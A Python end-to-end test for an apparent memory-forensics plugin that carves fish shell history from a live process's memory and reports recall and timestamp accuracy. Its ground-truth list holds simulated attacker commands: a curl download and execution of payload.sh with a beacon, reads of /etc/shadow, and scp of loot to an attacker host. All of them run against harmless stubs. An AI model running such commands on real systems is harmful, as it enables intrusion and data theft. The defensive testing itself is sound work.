"""End-to-end test of the carving logic against a real, running fish shell.

Starts an interactive fish in a pseudo-terminal with a throwaway HOME, types a
scripted list of commands (the ground truth), then reads the process's memory
through /proc/<pid>/maps + /proc/<pid>/mem -- the same view Volatility's
process layer gives the plugin from a memory image -- and runs the plugin's
carving functions on it.

Usage: python3 live_fish_test.py <path-to-fish> [--private] [--delete-history]
"""

import argparse
import os
import pty
import select
import shutil
import sys
import tempfile
import time

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
import fish as plugin  # noqa: E402

GROUND_TRUTH = [
    "echo hello-forensics",
    "sudo dnf install -y nmap",
    "curl -O http://10.0.0.5/payload.sh",
    "chmod +x payload.sh; ./payload.sh --beacon 10.0.0.5:4444",
    "for f in /etc/passwd /etc/shadow; cat $f | head -n 2; end",
    "set -x SECRET_TOKEN 'abc\\def'",
    "echo 'multi\nline'",
    "echo café ünïcødé 🐟",
    "ls",
    "scp loot.tar.gz attacker@203.0.113.9:/tmp/",
]


def drain(fd, seconds):
    end = time.time() + seconds
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.1)
        if r:
            try:
                os.read(fd, 65536)
            except OSError:
                return


STUB_COMMANDS = ["sudo", "dnf", "curl", "scp", "chmod", "cat", "head", "ls", "uname", "rm", "whoami"]


def sandbox(prefix="fishhome-"):
    """A throwaway HOME + working dir where the test commands are harmless stubs.

    The typed commands really run, so every external command they use resolves
    to a no-op script, and ./payload.sh is a no-op file. Returns (home, env).
    """
    home = tempfile.mkdtemp(prefix=prefix)
    stub_bin = os.path.join(home, "stub-bin")
    os.makedirs(stub_bin)
    for name in STUB_COMMANDS:
        path = os.path.join(stub_bin, name)
        with open(path, "w") as f:
            f.write("#!/bin/sh\nexit 0\n")
        os.chmod(path, 0o755)
    payload = os.path.join(home, "payload.sh")
    with open(payload, "w") as f:
        f.write("#!/bin/sh\nexit 0\n")
    os.chmod(payload, 0o755)
    env = {"HOME": home, "TERM": "dumb", "PATH": stub_bin, "LANG": "C.UTF-8"}
    return home, env


def spawn_fish(fish, argv, env):
    """fork a fish on a pty inside the sandbox; returns (pid, fd)."""
    pid, fd = pty.fork()
    if pid == 0:
        os.chdir(env["HOME"])
        os.execve(fish, argv, env)
    drain(fd, 2.0)
    return pid, fd


def read_regions(pid):
    """Mirrors Fish._collect_regions() using /proc instead of kernel structures."""
    anon, files = [], []
    with open(f"/proc/{pid}/maps") as maps, open(f"/proc/{pid}/mem", "rb", 0) as mem:
        for line in maps:
            parts = line.split(maxsplit=5)
            start, end = (int(x, 16) for x in parts[0].split("-"))
            perms = parts[1]
            inode = parts[4]
            name = parts[5].strip() if len(parts) > 5 else "Anonymous Mapping"
            file_backed = inode != "0"
            if not perms.startswith("r") or "x" in perms or name == "[stack]":
                continue
            if file_backed and not plugin.is_history_file(name):
                continue
            if name.startswith("[v"):  # [vvar], [vdso], [vsyscall]
                continue
            try:
                mem.seek(start)
                data = mem.read(end - start)
            except OSError:
                continue
            (files if file_backed else anon).append(plugin.Region(start, data, name))
    anon.sort(key=lambda r: r.start)
    return anon, files


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("fish")
    ap.add_argument("--private", action="store_true", help="run fish --private (nothing written to disk)")
    ap.add_argument("--delete-history", action="store_true", help="rm fish_history before the 'dump'")
    ap.add_argument("--clear-session", action="store_true", help="run 'history clear-session' before the 'dump'")
    args = ap.parse_args()

    home, env = sandbox()
    argv = [args.fish, "-i"] + (["--private"] if args.private else [])

    def spawn(argv):
        return spawn_fish(args.fish, argv, env)

    typed_at = {}

    def type_commands(fd, cmds):
        # 1.5 s apart, so a timestamp attributed to the wrong command shows up.
        for cmd in cmds:
            typed_at[cmd] = time.time()
            os.write(fd, cmd.encode() + b"\r")
            drain(fd, 1.5)

    # Session 1: a "previous" login. fish writes fish_history when it exits.
    session1 = GROUND_TRUTH[:5]
    session2 = GROUND_TRUTH[5:]
    pid1, fd1 = spawn([args.fish, "-i"])
    type_commands(fd1, session1)
    os.write(fd1, b"exit\r")
    drain(fd1, 1.0)
    os.waitpid(pid1, 0)

    hist = os.path.join(home, ".local/share/fish/fish_history")
    print(f"history file after session 1: {os.path.getsize(hist) if os.path.exists(hist) else 'missing'} bytes")

    # Session 2: still running when memory is acquired.
    pid, fd = spawn(argv)
    # Pressing Up loads the old history (fish reads the file lazily), as a user would.
    os.write(fd, b"\x1b[A\x03")
    drain(fd, 0.5)
    type_commands(fd, session2)
    if args.delete_history and os.path.exists(hist):
        os.remove(hist)  # attacker removes the file from another terminal
    if args.clear_session:
        os.write(fd, b"history clear-session 2>/dev/null; true\r")
        drain(fd, 0.5)

    t0 = time.time()
    anon, files = read_regions(pid)
    records = []
    for r in files + anon:
        records.extend(plugin.carve_yaml_records(r))
    records.extend(plugin.carve_history_items(anon))
    merged = plugin.merge_records(records)
    elapsed = time.time() - t0

    # What a perfect tool could recover: --private sessions never load the
    # history file and 'history clear-session' frees this session's items.
    expected = set(GROUND_TRUTH)
    if args.private:
        expected = set(session2)
    found = {e["command"] for e in merged}
    tp = expected & found
    bad_time = sorted(
        e["command"] for e in merged
        if e["command"] in typed_at and e["timestamp"] is not None
        and abs(e["timestamp"] - typed_at[e["command"]]) > 1.0
    )
    extra = found - expected - {"exit", "history clear-session 2>/dev/null; true"}

    total = sum(len(r.data) for r in anon + files)
    print(f"fish: {args.fish}  private={args.private}  delete_history={args.delete_history}  clear_session={args.clear_session}")
    print(f"scanned {len(anon)} anon + {len(files)} history-file regions, {total/1e6:.1f} MB in {elapsed:.2f}s")
    print(f"{'time (UTC)':20} {'technique':10} command")
    for e in merged:
        ts = time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(e["timestamp"])) if e["timestamp"] else "-"
        print(f"{ts:20} {','.join(sorted(e['techniques'])):10} {e['command']!r}")
    print(f"\nrecall: {len(tp)}/{len(expected)}   missed: {sorted(expected - found)}")
    print(f"false positives: {len(extra)} {sorted(extra)[:20]}")
    print(f"wrong timestamps (>1 s from when typed): {len(bad_time)} {bad_time}")

    os.kill(pid, 9)
    os.waitpid(pid, 0)
    shutil.rmtree(home, ignore_errors=True)


if __name__ == "__main__":
    main()
